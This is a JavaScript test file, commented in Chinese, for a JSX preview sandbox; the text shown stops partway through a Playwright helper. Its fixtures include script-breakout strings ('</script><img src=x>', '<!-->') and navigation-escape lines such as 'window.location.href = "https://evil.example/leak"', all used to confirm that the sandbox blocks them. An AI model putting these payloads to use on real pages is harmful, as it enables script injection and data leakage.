#!/usr/bin/env node
// r303 PKG-2: React 19 / JSX 离线安全沙箱内核单测 + Playwright Chromium/WebKit 真沙箱验证。
// 跑法：node tests/unit/check-r303-jsx-sandbox.mjs

import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { createRequire } from 'node:module';

import {
  JSX_SANDBOX_FLAGS,
  JSX_MAX_SOURCE_BYTES,
  JSX_COMPILE_CACHE_LIMIT,
  JSX_MAX_MESSAGES_PER_FRAME,
  JSX_MAX_MESSAGE_FIELD_LEN,
  JSX_MSG_CHANNEL,
  JSX_SANDBOX_CSP,
  isJsxLang,
  createSandboxToken,
  decodeVlqLineMap,
  mapSandboxLineToSource,
  escapeJsForInlineScript,
  assertNoRawScriptBreakout,
  staticSecurityPrecheck,
  compileJsxSource,
  clearJsxCompileCache,
  getJsxCompileCacheSize,
  buildJsxSrcDoc,
  prepareJsxSandbox,
  validateSandboxMessage,
} from '../../client/src/utils/jsxSandbox.js';
import {
  PREVIEW_ERR_LABEL,
  normalizePreviewErr,
  formatPreviewErrors,
} from '../../client/src/utils/previewErrors.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const repoRoot = path.resolve(__dirname, '../..');
const clientDir = path.join(repoRoot, 'client');
const clientRequire = createRequire(path.join(clientDir, 'package.json'));

let passedChecks = 0;
function pass(name) {
  passedChecks++;
  console.log(`  ✓ ${name}`);
}

console.log('=== 1. 纯逻辑与契约校验 ===');

// 1.1 基础常量与安全属性
assert.equal(JSX_SANDBOX_FLAGS, 'allow-scripts allow-forms');
assert.ok(!JSX_SANDBOX_FLAGS.includes('allow-same-origin'));
assert.ok(!JSX_SANDBOX_FLAGS.includes('allow-modals'));
assert.ok(!JSX_SANDBOX_FLAGS.includes('allow-popups'));
assert.ok(!JSX_SANDBOX_FLAGS.includes('allow-top-navigation'));
assert.ok(JSX_SANDBOX_CSP.includes("default-src 'none'"));
assert.ok(JSX_SANDBOX_CSP.includes("connect-src 'none'"));
assert.ok(JSX_SANDBOX_CSP.includes("child-src 'none'"));
assert.ok(JSX_SANDBOX_CSP.includes("worker-src 'none'"));
assert.ok(!JSX_SANDBOX_CSP.includes('unsafe-eval'));
assert.equal(isJsxLang('jsx'), true);
assert.equal(isJsxLang('TSX'), true);
assert.equal(isJsxLang('react'), true);
assert.equal(isJsxLang('html'), false);
assert.equal(isJsxLang(''), false);
{
  const t1 = createSandboxToken();
  const t2 = createSandboxToken();
  assert.ok(t1.length >= 16 && t1 !== t2);
}
pass('sandbox 标志、严格 CSP、语言标识与随机令牌');

// 1.2 previewErrors.js JSX 扩展分类
{
  for (const key of ['error', 'reject', 'console', 'net', 'blank', 'compile', 'import', 'csp', 'timeout', 'size']) {
    assert.ok(PREVIEW_ERR_LABEL[key], `PREVIEW_ERR_LABEL 缺少 ${key}`);
  }
  const c = normalizePreviewErr({ type: 'compile', msg: 'Unexpected token', line: 5, col: 3 });
  assert.equal(c.type, 'compile');
  assert.equal(c.line, 5);
  assert.match(c.text, /Unexpected token \(行 5:3\)/);
  const src = Array.from({ length: 8 }, (_, i) => `const line${i + 1} = ${i + 1};`).join('\n');
  const formatted = formatPreviewErrors([c], src);
  assert.match(formatted, /\[编译错误\]/);
  assert.match(formatted, /> 5 {2}const line5 = 5;/);

  const imp = normalizePreviewErr({ type: 'import', msg: '不支持 axios', line: 1 });
  assert.equal(imp.type, 'import');
  assert.equal(imp.line, 1);

  const csp = normalizePreviewErr({ type: 'csp', msg: '禁止导航', line: 3 });
  assert.equal(csp.type, 'csp');
  assert.equal(csp.line, 3);

  const to = normalizePreviewErr({ type: 'timeout' });
  assert.equal(to.type, 'timeout');
  assert.match(to.text, /超时/);

  const sz = normalizePreviewErr({ type: 'size' });
  assert.equal(sz.type, 'size');
  assert.match(sz.text, /上限/);
}
pass('previewErrors.js 新增 JSX 报错分类与源码片段联动');

// 1.3 jsxRuntimeEntry.js 约束检查（具名导入 80-100 个图标，严禁 import * as Lucide）
{
  const entrySrc = fs.readFileSync(path.join(clientDir, 'src/sandbox/jsxRuntimeEntry.js'), 'utf8');
  const entryNoComments = entrySrc.replace(/\/\/[^\n]*/g, '').replace(/\/\*[\s\S]*?\*\//g, '');
  assert.doesNotMatch(entryNoComments, /import\s+\*\s+as\s+\w+\s+from\s+['"]lucide-react['"]/, '禁止全量通配导入 lucide-react');
  const m = entrySrc.match(/import\s*\{([\s\S]*?)\}\s*from\s*['"]lucide-react['"]/);
  assert.ok(m, '应存在 lucide-react 显式具名导入');
  const names = m[1]
    .replace(/\/\/[^\n]*/g, '')
    .split(',')
    .map((s) => s.trim())
    .filter(Boolean);
  assert.ok(names.length >= 80 && names.length <= 100, `lucide-react 具名图标数应在 80-100，实际为 ${names.length}`);
}
pass('jsxRuntimeEntry.js 具名图标数量与无全量通配导入检查');

// 1.4 sucrase 转译、256 KiB 上限、32 条 LRU 缓存与编译错误 0 偏差行号
{
  clearJsxCompileCache();
  assert.equal(getJsxCompileCacheSize(), 0);

  // 超限校验（256 KiB + 1）
  const huge = 'const a = "' + 'x'.repeat(JSX_MAX_SOURCE_BYTES) + '";';
  const hugeRes = await compileJsxSource(huge);
  assert.equal(hugeRes.ok, false);
  assert.equal(hugeRes.error.type, 'size');

  // 无 import React + Fragment + TSX 泛型/interface
  const tsxSample = [
    'interface Item { id: number; label: string; }',
    'export default function App() {',
    '  const items: Item[] = [{ id: 1, label: "ok" }];',
    '  return <>{items.map((it) => <span key={it.id}>{it.label}</span>)}</>;',
    '}',
  ].join('\n');
  const r1 = await compileJsxSource(tsxSample);
  assert.equal(r1.ok, true);
  assert.equal(r1.cached, false);
  assert.match(r1.code, /require\(["']react\/jsx-runtime["']\)/);

  const r1Again = await compileJsxSource(tsxSample);
  assert.equal(r1Again.ok, true);
  assert.equal(r1Again.cached, true);

  // 第 5 行编译期语法错 → 精确返回 line === 5
  const badSyntax = [
    'export default function Broken() {',
    '  const a = 1;',
    '  const b = 2;',
    '  const c = 3;',
    '  return (<div><span></div>);',
    '}',
  ].join('\n');
  const badRes = await compileJsxSource(badSyntax);
  assert.equal(badRes.ok, false);
  assert.equal(badRes.error.type, 'compile');
  assert.equal(badRes.error.line, 5, `期望语法错第 5 行，实际 ${badRes.error.line}`);

  // 32 条 LRU 淘汰校验
  clearJsxCompileCache();
  for (let i = 1; i <= JSX_COMPILE_CACHE_LIMIT; i++) {
    const res = await compileJsxSource(`export default function C${i}() { return <div>${i}</div>; }`);
    assert.equal(res.ok, true);
    assert.equal(res.cached, false);
  }
  assert.equal(getJsxCompileCacheSize(), JSX_COMPILE_CACHE_LIMIT);
  // 访问第 1 条使其续命为最近使用
  const hit1 = await compileJsxSource('export default function C1() { return <div>1</div>; }');
  assert.equal(hit1.cached, true);
  // 写入第 33 条，应淘汰最旧的第 2 条
  const r33 = await compileJsxSource('export default function C33() { return <div>33</div>; }');
  assert.equal(r33.cached, false);
  assert.equal(getJsxCompileCacheSize(), JSX_COMPILE_CACHE_LIMIT);
  const stillHit1 = await compileJsxSource('export default function C1() { return <div>1</div>; }');
  assert.equal(stillHit1.cached, true, '第 1 条续命后不应被淘汰');
  const evicted2 = await compileJsxSource('export default function C2() { return <div>2</div>; }');
  assert.equal(evicted2.cached, false, '第 2 条应被 LRU 淘汰');
}
pass('sucrase 懒编译、256 KiB 上限、0 偏差编译行号与 32 条 LRU 缓存');

// 1.5 VLQ SourceMap 解码与多行 TSX 精确映射
{
  const tsxWithTypes = [
    'interface User {',
    '  id: number;',
    '  name: string;',
    '  role: "admin" | "guest";',
    '}',
    'export default function App() {',
    '  const u: User = { id: 1, name: "A", role: "admin" };',
    '  // 第 8 行注释',
    '  throw new Error("line-9-boom");',
    '}',
  ].join('\n');
  const compiled = await compileJsxSource(tsxWithTypes);
  assert.equal(compiled.ok, true);
  const compiledLines = compiled.code.split('\n');
  const throwCompiledIdx = compiledLines.findIndex((l) => l.includes('line-9-boom'));
  assert.ok(throwCompiledIdx >= 0);
  const mappedOrigLine = mapSandboxLineToSource(throwCompiledIdx + 1, compiled.lineMap);
  assert.equal(mappedOrigLine, 9, `VLQ 映射期望第 9 行，实际 ${mappedOrigLine}`);
  assert.deepEqual(decodeVlqLineMap(''), [0]);
}
pass('25 行 VLQ SourceMap 解码与 TSX 行号还原');

// 1.6 JS 词法感知安全转义（字符串/普通模板/String.raw/RegExp/注释/while (i --> 0)）
{
  // 字符串与普通模板
  const s1 = 'const a = "</script><img src=x><!--test-->"; const b = `hi ${1} </script> <!-- -->`; return a + "|" + b;';
  const e1 = escapeJsForInlineScript(s1);
  assert.doesNotThrow(() => assertNoRawScriptBreakout(e1));
  assert.equal(new Function(e1)(), '</script><img src=x><!--test-->|hi 1 </script> <!-- -->');

  // String.raw 语义与原始反斜杠 100% 保留 + 行数一致
  const sRaw = 'return String.raw`line1\\n</script><!--${1 + 2}-->\nline2`;';
  const eRaw = escapeJsForInlineScript(sRaw);
  assert.doesNotThrow(() => assertNoRawScriptBreakout(eRaw));
  assert.equal(eRaw.split('\n').length, sRaw.split('\n').length, 'String.raw 转义不改变物理行数');
  assert.equal(new Function(eRaw)(), String.raw`line1\n</script><!--${1 + 2}-->` + '\nline2');

  // RegExp 字面量含危险序列（不加 g 避免 lastIndex 状态干扰，同时验证字符类 [a/b] 不误截断正则）
  const sReValid = 'const r = /<!--|-->|<\\/[s]cript>|[a/b]/i; return [r.test("<!--"), r.test("-->"), r.test("</script>"), r.test("a")];';
  const eRe = escapeJsForInlineScript(sReValid);
  assert.doesNotThrow(() => assertNoRawScriptBreakout(eRe));
  assert.deepEqual(new Function(eRe)(), [true, true, true, true]);

  // while (i --> 0) 运算符语境保护
  const sLoop = 'let i = 4, sum = 0; while (i --> 0) { sum += i; } return sum;';
  const eLoop = escapeJsForInlineScript(sLoop);
  assert.doesNotThrow(() => assertNoRawScriptBreakout(eLoop));
  assert.equal(new Function(eLoop)(), 6);

  // 注释内中和并保留行数
  const sComment = '// </script> <!-- -->\n/* multi\n </script>\n --> */\nreturn 42;';
  const eComment = escapeJsForInlineScript(sComment);
  assert.doesNotThrow(() => assertNoRawScriptBreakout(eComment));
  assert.equal(eComment.split('\n').length, sComment.split('\n').length);
  assert.equal(new Function(eComment)(), 42);

  // BUG-PKG2-02 回归：重叠序列 `<!-->` 与奇数个反斜杠紧贴 `<`（字符串/模板/正则/注释）语义 100% 等价
  {
    const overlapStr = 'return "<!-->" + `<!-->` + "<!--><!--></script>";';
    const escOverlap = escapeJsForInlineScript(overlapStr);
    assert.doesNotThrow(() => assertNoRawScriptBreakout(escOverlap));
    assert.equal(new Function(escOverlap)(), '<!--><!--><!--><!--></script>');

    // JSX 含 {"<!-->"} 完整走 compileJsxSource 不应触发 SCRIPT_BREAKOUT_BLOCKED
    const jsxOverlap = 'export default function C() { return <div>{"<!-->"}</div>; }';
    const jsxOverlapRes = await compileJsxSource(jsxOverlap);
    assert.equal(jsxOverlapRes.ok, true, `JSX 含 <!--> 应成功编译转义: ${JSON.stringify(jsxOverlapRes.error)}`);

    // 奇数/偶数个反斜杠紧贴 `<` 的字符串与正则求值 100% 等价
    const bsStr = 'return ["\\<!--", "\\\\<!--", "\\\\\\<!--", "\\<!-->", "\\</script>"];';
    const escBsStr = escapeJsForInlineScript(bsStr);
    assert.doesNotThrow(() => assertNoRawScriptBreakout(escBsStr));
    assert.deepEqual(new Function(escBsStr)(), new Function(bsStr)());

    const bsRe = 'const r1 = /\\<!--/; const r2 = /\\\\<!--/; const r3 = /\\<!-->/; return [r1.test("<!--"), r2.test("\\\\<!--"), r3.test("<!-->")];';
    const escBsRe = escapeJsForInlineScript(bsRe);
    assert.doesNotThrow(() => assertNoRawScriptBreakout(escBsRe));
    assert.deepEqual(new Function(escBsRe)(), [true, true, true]);

    // 注释中的重叠 `<!-->` 同样彻底中和
    const overlapCmt = '// <!-->\n/* <!--><!--> */\nreturn 1;';
    const escOverlapCmt = escapeJsForInlineScript(overlapCmt);
    assert.doesNotThrow(() => assertNoRawScriptBreakout(escOverlapCmt));
    assert.equal(escOverlapCmt.split('\n').length, overlapCmt.split('\n').length);
  }

  // 兜底正则断言拒收未转义输入
  assert.throws(() => assertNoRawScriptBreakout('const x = "</SCRIPT>";'));
  assert.throws(() => assertNoRawScriptBreakout('const x = "<!--";'));
  assert.throws(() => assertNoRawScriptBreakout('const x = "-->";'));
}
pass('JS 词法感知转义（含重叠 <!--> 与奇数反斜杠 \\<!-- 语义等价）与兜底断言');

// 1.7 词法感知静态预检
{
  // 合法放行（字符串、模板静态文本、注释、JSX 文本、普通同名变量）
  const safeCode = [
    '// window.location.href = "https://evil.example"',
    '/* globalThis.location.assign("x") */',
    'const s1 = "window.location";',
    'const s2 = `self.location and document.location`;',
    'const location = "beijing";',
    'const open = true;',
    'const nested = foo.window.location;',
  ].join('\n');
  assert.equal(staticSecurityPrecheck(safeCode).ok, true);

  const safeJsx = [
    'export default function Safe() {',
    '  const location = "local";',
    '  return <div>Do not use window.location or document.location here: {location}</div>;',
    '}',
  ].join('\n');
  assert.equal((await compileJsxSource(safeJsx)).ok, true);

  // 各类显式非法访问必须拦截并返回精准行号
  const blockedCases = [
    ['const a = 1;\nwindow.location.href = "https://evil.example";', 2],
    ['globalThis.location.assign("https://evil.example");', 1],
    ['const x = 1;\nconst y = 2;\nself.location.replace("x");', 3],
    ['document.location = "https://evil.example";', 1],
    ['const x = window["location"];', 1],
    ['const x = window?.location?.href;', 1],
    ['const s = `hi ${window.location.href}`;', 1],
  ];
  for (const [code, expectedLine] of blockedCases) {
    const res = staticSecurityPrecheck(code);
    assert.equal(res.ok, false, `应拦截: ${code}`);
    assert.equal(res.line, expectedLine, `拦截行号不匹配: ${code}`);
  }

  // 多行 TSX 中静态预检应经 VLQ 映射返回原始 TSX 行号
  const blockedTsx = [
    'interface NavCfg {',                              // 1
    '  url: string;',                                  // 2
    '}',                                               // 3
    'export default function BadNav() {',              // 4
    '  const cfg: NavCfg = { url: "https://a.com" };', // 5
    '  window.location.href = cfg.url;',               // 6
    '  return <div>bad</div>;',                        // 7
    '}',                                               // 8
  ].join('\n');
  const blockedTsxRes = await compileJsxSource(blockedTsx);
  assert.equal(blockedTsxRes.ok, false);
  assert.equal(blockedTsxRes.error.type, 'csp');
  assert.equal(blockedTsxRes.error.line, 6, `TSX 静态预检应还原第 6 行，实际 ${blockedTsxRes.error.line}`);
  // BUG-PKG2-01 回归：带插值模板之后的明文 window.location 必须拦截，合法模板不得误报，且插值内外列号精确
  {
    const afterInterpAttack = [
      'const label = `Hello ${who}`;',
      'window.location.href = "https://evil.example/leak";',
    ].join('\n');
    const rAttack = staticSecurityPrecheck(afterInterpAttack);
    assert.equal(rAttack.ok, false, '带插值模板后的明文 window.location 必须拦截');
    assert.equal(rAttack.line, 2);
    assert.equal(rAttack.col, 1);

    const afterInterpSafe = [
      'const label = `Hello ${who}`;',
      'const tip = `tip: avoid window.location`;',
      'const next = `Hi ${a} and ${b}`;',
      'const msg = `still safe: document.location`;',
    ].join('\n');
    assert.equal(
      staticSecurityPrecheck(afterInterpSafe).ok,
      true,
      '带插值模板之后的合法模板字面量不得误报',
    );

    // 插值内部精确列号验证：`const s = `hi ${window.location}`;` -> `window` 从 1-based 第 17 列开始
    const insideInterp = 'const s = `hi ${window.location}`;';
    const rInside = staticSecurityPrecheck(insideInterp);
    assert.equal(rInside.ok, false);
    assert.equal(rInside.line, 1);
    assert.equal(rInside.col, insideInterp.indexOf('window') + 1, `插值内列号应为 ${insideInterp.indexOf('window') + 1}，实际 ${rInside.col}`);

    // 经 compileJsxSource 端到端校验带插值模板组件后的 window.location 拦截
    const jsxAfterInterp = [
      'export default function Bad({ who }: { who: string }) {',
      '  const label = `Hello ${who}`;',
      '  window.location.href = "https://evil.example/";',
      '  return <div>{label}</div>;',
      '}',
    ].join('\n');
    const compAttack = await compileJsxSource(jsxAfterInterp);
    assert.equal(compAttack.ok, false);
    assert.equal(compAttack.error.type, 'csp');
    assert.equal(compAttack.error.line, 3);
  }
}
pass('词法感知静态预检（含带插值模板后拦截、合法模板零误报与精确行列号）');

// 1.8 父页四重 postMessage 校验工具
{
  const fakeWin = {};
  const otherWin = {};
  const token = 'tok_abc123';
  const lineMap = [0, 1, 5, 9];
  const counter = { count: 0 };

  // 错误 source / origin / token / kind 均拒收
  assert.equal(validateSandboxMessage({ source: otherWin, origin: 'null', data: { [JSX_MSG_CHANNEL]: { token, kind: 'ready' } } }, { expectedWindow: fakeWin, expectedToken: token }), null);
  assert.equal(validateSandboxMessage({ source: fakeWin, origin: 'https://evil.example', data: { [JSX_MSG_CHANNEL]: { token, kind: 'ready' } } }, { expectedWindow: fakeWin, expectedToken: token }), null);
  assert.equal(validateSandboxMessage({ source: fakeWin, origin: 'null', data: { [JSX_MSG_CHANNEL]: { token: 'wrong', kind: 'ready' } } }, { expectedWindow: fakeWin, expectedToken: token }), null);
  assert.equal(validateSandboxMessage({ source: fakeWin, origin: 'null', data: { [JSX_MSG_CHANNEL]: { token, kind: 'unknown_kind' } } }, { expectedWindow: fakeWin, expectedToken: token }), null);

  // ready 不计入错误上限
  const ready = validateSandboxMessage(
    { source: fakeWin, origin: 'null', data: { [JSX_MSG_CHANNEL]: { token, kind: 'ready' } } },
    { expectedWindow: fakeWin, expectedToken: token, messageCounter: counter },
  );
  assert.deepEqual(ready, { kind: 'ready' });
  assert.equal(counter.count, 0);

  // 长字段截断 <= 2048 + VLQ 映射
  const longMsg = 'E'.repeat(5000);
  const errEv = validateSandboxMessage(
    {
      source: fakeWin,
      origin: 'null',
      data: { [JSX_MSG_CHANNEL]: { token, kind: 'error', msg: longMsg, compiledLine: 3, col: 7 } },
    },
    { expectedWindow: fakeWin, expectedToken: token, lineMap, messageCounter: counter },
  );
  assert.equal(errEv.kind, 'error');
  assert.equal(errEv.line, 9);
  assert.equal(errEv.record.msg.length, JSX_MAX_MESSAGE_FIELD_LEN);
  assert.equal(errEv.normalized.line, 9);

  // 单帧上限 50 条截断
  const capCounter = { count: 0 };
  for (let i = 0; i < JSX_MAX_MESSAGES_PER_FRAME; i++) {
    const r = validateSandboxMessage(
      { source: fakeWin, origin: 'null', data: { [JSX_MSG_CHANNEL]: { token, kind: 'console', msg: `m${i}` } } },
      { expectedWindow: fakeWin, expectedToken: token, messageCounter: capCounter },
    );
    assert.ok(r);
  }
  const over = validateSandboxMessage(
    { source: fakeWin, origin: 'null', data: { [JSX_MSG_CHANNEL]: { token, kind: 'console', msg: 'overflow' } } },
    { expectedWindow: fakeWin, expectedToken: token, messageCounter: capCounter },
  );
  assert.equal(over, null, '第 51 条消息应被单帧上限丢弃');

  // BUG-PKG2-03 回归：不可字符串化对象（{ toString: null, valueOf: null } / Object.create(null)）绝不抛 TypeError
  const unstringifiable = { toString: null, valueOf: null };
  const nullProto = Object.create(null);
  assert.doesNotThrow(() => {
    const rBadKind1 = validateSandboxMessage(
      { source: fakeWin, origin: 'null', data: { [JSX_MSG_CHANNEL]: { token, kind: unstringifiable } } },
      { expectedWindow: fakeWin, expectedToken: token },
    );
    assert.equal(rBadKind1, null);

    const rBadKind2 = validateSandboxMessage(
      { source: fakeWin, origin: 'null', data: { [JSX_MSG_CHANNEL]: { token, kind: nullProto } } },
      { expectedWindow: fakeWin, expectedToken: token },
    );
    assert.equal(rBadKind2, null);

    const rBadFields = validateSandboxMessage(
      {
        source: fakeWin,
        origin: 'null',
        data: {
          [JSX_MSG_CHANNEL]: {
            token,
            kind: 'error',
            msg: unstringifiable,
            code: nullProto,
            pkg: unstringifiable,
          },
        },
      },
      { expectedWindow: fakeWin, expectedToken: token },
    );
    assert.ok(rBadFields);
    assert.equal(rBadFields.kind, 'error');
    assert.equal(rBadFields.record.msg, '沙箱运行时错误');
    assert.equal(rBadFields.record.code, undefined);
    assert.equal(rBadFields.record.pkg, undefined);
  });
}
pass('父页四重 postMessage 安全校验（含不可字符串化对象安全防御与上限截断）');

// ── 2. 构建真实离线 Runtime 并验证 srcDoc 结构 ──────────────────────────────
console.log('=== 2. 真实离线 Runtime 打包与 srcDoc 拼装校验 ===');

const esbuild = clientRequire('esbuild');
const rtBuild = await esbuild.build({
  entryPoints: [path.join(clientDir, 'src/sandbox/jsxRuntimeEntry.js')],
  bundle: true,
  format: 'iife',
  globalName: '__cguiRt',
  platform: 'browser',
  target: ['es2020', 'safari15'],
  minify: true,
  treeShaking: true,
  write: false,
  define: { 'process.env.NODE_ENV': '"production"' },
});
const RUNTIME_JS = rtBuild.outputFiles[0].text.replace(/(["'])<script/gi, '$1\\x3cscript');
const BASE_CSS = fs.readFileSync(path.join(clientDir, 'src/sandbox/sandboxBase.css'), 'utf8');
assert.doesNotThrow(() => assertNoRawScriptBreakout(RUNTIME_JS, 'RUNTIME_JS'));
assert.ok(!/<\/style/i.test(BASE_CSS));

{
  const prepared = await prepareJsxSandbox('export default () => <div>ok</div>;', {
    runtimeJs: RUNTIME_JS,
    baseCss: BASE_CSS,
  });
  assert.equal(prepared.ok, true);
  assert.equal((prepared.srcDoc.match(/<script>/g) || []).length, 2, 'srcDoc 应严格包含 2 段 <script>');
  assert.equal((prepared.srcDoc.match(/<\/script>/g) || []).length, 2, 'srcDoc 应严格包含 2 段 </script>');
  assert.match(prepared.srcDoc, /<head>\n<meta http-equiv="Content-Security-Policy"/);
  assert.throws(() =>
    buildJsxSrcDoc({
      compiledCode: 'const bad = "</script><img src=x>";',
      token: 'tok',
      runtimeJs: RUNTIME_JS,
      baseCss: BASE_CSS,
    }),
  );
}
pass('离线 Runtime 打包无危险序列 & 双段 <script> srcDoc 拼装断言');

// 2.2 真实 Vite 6 插件异步拆包验证（确保 sucrase 与 virtual:cgui-jsx-sandbox-runtime 均不进主入口 chunk）
{
  const viteMod = await import(path.join(clientDir, 'node_modules/vite/dist/node/index.js'));
  const viteConfigMod = await import(path.join(clientDir, 'vite.config.js'));
  const userConfig = viteConfigMod.default;
  const runtimePlugin = (userConfig.plugins || []).find((p) => p && p.name === 'cgui-jsx-sandbox-runtime');
  assert.ok(runtimePlugin, 'client/vite.config.js 必须注册 cgui-jsx-sandbox-runtime 插件');

  const testEntryPlugin = {
    name: 'r303-test-entry',
    resolveId(id) {
      if (id === 'virtual:r303-test-entry') return '\0virtual:r303-test-entry';
      return null;
    },
    load(id) {
      if (id === '\0virtual:r303-test-entry') {
        const target = JSON.stringify(path.join(clientDir, 'src/utils/jsxSandbox.js'));
        return `import { prepareJsxSandbox } from ${target}; globalThis.__r303TestEntry = prepareJsxSandbox;`;
      }
      return null;
    },
  };

  const buildOutput = await viteMod.build({
    root: clientDir,
    configFile: false,
    logLevel: 'silent',
    plugins: [testEntryPlugin, runtimePlugin],
    build: {
      write: false,
      rollupOptions: {
        input: 'virtual:r303-test-entry',
      },
    },
  });
  const chunks = (Array.isArray(buildOutput) ? buildOutput[0] : buildOutput).output.filter((o) => o.type === 'chunk');
  const entryChunk = chunks.find((c) => c.isEntry);
  assert.ok(entryChunk, 'Vite build 应产出测试入口 chunk');
  const asyncChunks = chunks.filter((c) => !c.isEntry);
  assert.equal(entryChunk.dynamicImports.length, 2, `应有 2 个独立异步动态 chunk，实际: ${JSON.stringify(entryChunk.dynamicImports)}`);
  assert.ok(asyncChunks.length >= 2, `sucrase 与 virtual runtime 应各自拆入独立异步 chunk，实际异步 chunk 数: ${asyncChunks.length}`);
  assert.ok(!entryChunk.moduleIds.some((id) => id.includes('virtual:cgui-jsx-sandbox-runtime')), '入口 chunk 不得内联 virtual runtime 模块');
  assert.ok(!entryChunk.moduleIds.some((id) => id.includes('sucrase')), '入口 chunk 不得内联 sucrase 模块');
  assert.ok(asyncChunks.some((c) => c.moduleIds.some((id) => id.includes('virtual:cgui-jsx-sandbox-runtime'))), '应存在独立的 virtual runtime 异步 chunk');
  assert.ok(asyncChunks.some((c) => c.moduleIds.some((id) => id.includes('sucrase'))), '应存在独立的 sucrase 异步 chunk');

  // 校验 handleHotUpdate 对入口文件与样式文件均正确失效虚拟模块缓存
  let invalidated = 0;
  const fakeMod = { id: '\0virtual:cgui-jsx-sandbox-runtime' };
  const fakeServer = {
    moduleGraph: {
      getModuleById: (id) => (id === fakeMod.id ? fakeMod : null),
      invalidateModule: () => { invalidated++; },
    },
  };
  const hmr1 = runtimePlugin.handleHotUpdate({
    file: path.join(clientDir, 'src/sandbox/jsxRuntimeEntry.js'),
    server: fakeServer,
  });
  const hmr2 = runtimePlugin.handleHotUpdate({
    file: path.join(clientDir, 'src/sandbox/sandboxBase.css'),
    server: fakeServer,
  });
  assert.equal(hmr1?.[0], fakeMod);
  assert.equal(hmr2?.[0], fakeMod);
  assert.equal(invalidated, 2, '入口与样式变更均应触发虚拟模块缓存失效');
}
pass('Vite 6 插件实测：virtual:cgui-jsx-sandbox-runtime 与 sucrase 均拆入独立异步 chunk 且 HMR 缓存失效正常');

// ── 3. Playwright Chromium + WebKit 双引擎真沙箱实测 ────────────────────────
console.log('=== 3. Playwright Chromium + WebKit 双引擎真沙箱实测 ===');

const { chromium, webkit } = await import('playwright');

const HOST_URL = 'http://cgui-sandbox-host.local/';
const HOST_COOKIE_SECRET = 'cgui_host_secret_987654321';

async function runSandboxCase(browser, engineName, source, opts = {}) {
  const context = await browser.newContext();
  const page = await context.newPage();

  const externalRequests = [];
  let dialogCount = 0;
  page.on('dialog', async (d) => {
    dialogCount++;
    await d.dismiss().catch(() => {});
  });
  page.on('request', (req) => {
    const u = req.url();
    if (u === HOST_URL || u.startsWith('data:') || u.startsWith('blob:') || u.startsWith('about:')) return;
    externalRequests.push(u);
  });

  // 仅虚拟拦截宿主单页 HTML（带宿主 Cookie），不搭假服务进程，其它所有请求一律拒网并计数
  await page.route('**/*', async (route) => {
    const u = route.request().url();
    if (u === HOST_URL) {
      await route.fulfill({
        status: 200,
        contentType: 'text/html; charset=utf-8',
        headers: { 'Set-Cookie': `cgui_session=${HOST_COOKIE_SECRET}; Path=/` },
        body: '<!DOCTYPE html><html><head><meta charset="utf-8"><title>Host</title></head><body><div id="host"></div></body></html>',
      });
      return;
    }
    await route.abort('blockedbyclient');
  });

  try {
    await page.goto(HOST_URL, { waitUntil: 'domcontentloaded' });
    const prepared = await prepareJsxSandbox(source, {
      runtimeJs: RUNTIME_JS,
      baseCss: BASE_CSS,
      lang: opts.lang || 'tsx',
    });
    if (!prepared.ok) {
      return { prepared, messages: [], externalRequests, dialogCount, loadCount: 0, page };
    }

    // 在宿主页面挂载带严格 sandbox 属性的 iframe，并安装四重校验监听 + 二次 load 熔断
    await page.evaluate(
      ({ srcDoc, flags, channel, token }) => {
        window.__cguiEvents = [];
        window.__cguiLoadCount = 0;
        window.__cguiUnmountedOnSecondLoad = false;
        window.__cguiUnmountedOnFirstLoadNoHandshake = false;
        window.__cguiReady = false;
        window.__cguiLoaded = false;
        let handshakeTimer = null;

        const iframe = document.createElement('iframe');
        iframe.id = 'sandbox-frame';
        iframe.setAttribute('sandbox', flags);
        iframe.style.width = '800px';
        iframe.style.height = '600px';

        window.addEventListener('message', (ev) => {
          if (!iframe.contentWindow || ev.source !== iframe.contentWindow) return;
          if (ev.origin !== 'null') return;
          const d = ev.data;
          if (!d || typeof d !== 'object' || !Object.prototype.hasOwnProperty.call(d, channel)) return;
          const p = d[channel];
          if (!p || typeof p !== 'object' || p.token !== token) return;
          if (p.kind === 'ready') window.__cguiReady = true;
          if (p.kind === 'loaded') {
            window.__cguiLoaded = true;
            if (handshakeTimer) {
              clearTimeout(handshakeTimer);
              handshakeTimer = null;
            }
          }
          window.__cguiEvents.push({
            origin: ev.origin,
            kind: p.kind,
            msg: p.msg,
            compiledLine: p.compiledLine ?? null,
            col: p.col ?? null,
            code: p.code ?? null,
            pkg: p.pkg ?? null,
          });
        });

        iframe.addEventListener('load', () => {
          window.__cguiLoadCount++;
          if (window.__cguiLoadCount >= 2) {
            if (handshakeTimer) {
              clearTimeout(handshakeTimer);
              handshakeTimer = null;
            }
            window.__cguiUnmountedOnSecondLoad = true;
            window.__cguiEvents.push({
              origin: 'null',
              kind: 'csp',
              msg: '检测到沙箱尝试动态导航逃逸（异常二次加载），已立即卸载并阻断预览',
              compiledLine: null,
              col: null,
              code: 'SECOND_LOAD_NAV_ESCAPE',
              pkg: null,
            });
            iframe.remove();
            return;
          }
          if (window.__cguiLoadCount === 1 && !window.__cguiLoaded) {
            handshakeTimer = setTimeout(() => {
              handshakeTimer = null;
              if (window.__cguiLoaded || !iframe.isConnected) return;
              window.__cguiUnmountedOnFirstLoadNoHandshake = true;
              window.__cguiEvents.push({
                origin: 'null',
                kind: 'csp',
                msg: '检测到沙箱首载前动态混淆导航劫持（缺失有效加载握手），已立即卸载并阻断预览',
                compiledLine: null,
                col: null,
                code: 'FIRST_LOAD_NO_HANDSHAKE',
                pkg: null,
              });
              iframe.remove();
            }, 80);
          }
        });

        iframe.srcdoc = srcDoc;
        document.getElementById('host').appendChild(iframe);
      },
      {
        srcDoc: prepared.srcDoc,
        flags: JSX_SANDBOX_FLAGS,
        channel: JSX_MSG_CHANNEL,
        token: prepared.token,
      },
    );

    await page.waitForFunction(
      () => window.__cguiReady === true
        || window.__cguiLoadCount >= 2
        || window.__cguiUnmountedOnFirstLoadNoHandshake === true,
      { timeout: 6000 },
    );

    if (typeof opts.afterReady === 'function') {
      await opts.afterReady(page, prepared);
    }

    // 留短暂时间捕捉异步回调或潜在外联
    await page.waitForTimeout(opts.settleMs ?? 120);

    const hostState = await page.evaluate(() => ({
      events: window.__cguiEvents,
      loadCount: window.__cguiLoadCount,
      unmountedOnSecondLoad: window.__cguiUnmountedOnSecondLoad,
      unmountedOnFirstLoadNoHandshake: window.__cguiUnmountedOnFirstLoadNoHandshake,
